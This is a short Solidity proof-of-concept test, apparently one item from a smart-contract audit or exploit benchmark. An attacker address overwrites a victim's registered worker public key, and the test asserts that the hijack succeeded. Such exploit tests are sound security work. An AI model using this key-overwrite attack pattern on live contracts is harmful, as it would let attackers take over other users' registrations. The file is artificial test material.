// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_256_L14_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address victim = address(0xB0B);
        address attacker = address(0xA11CE);

        bytes memory victimKey = hex"deadbeef";
        bytes memory attackerKey = hex"cafebabe";

        // Victim registers their public key normally
        vm.prank(victim);
        blueprint.setWorkerPublicKey(victimKey);

        // Attacker attempts to front-run / overwrite the victim's key
        vm.prank(attacker);
        blueprint.setWorkerPublicKey(attackerKey);

        // Harmful outcome: attacker's key should be stored for the victim
        bytes memory stored = blueprint.getWorkerPublicKey(victim);
        assertEq(stored, attackerKey, "worker key hijack failed");
    }
}
